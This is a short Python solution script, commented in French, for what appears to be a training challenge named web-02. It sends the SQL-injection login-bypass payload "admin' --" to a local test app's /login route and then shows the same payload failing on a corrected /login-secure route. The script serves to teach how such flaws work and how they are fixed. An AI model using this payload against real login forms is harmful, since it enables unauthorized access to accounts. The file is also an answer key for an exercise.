"""Solution web-02 : injection SQL. Lance depuis ce dossier : python3 solve.py"""
from app import app

client = app.test_client()

payload = {"username": "admin' --", "password": "peu importe"}
r = client.post("/login", data=payload)
print("Payload vulnérable :", payload)
print("Réponse            :", r.get_data(as_text=True), r.status_code)

# Le même payload échoue sur la version corrigée
r2 = client.post("/login-secure", data=payload)
print("Version corrigée   :", r2.get_data(as_text=True), r2.status_code)
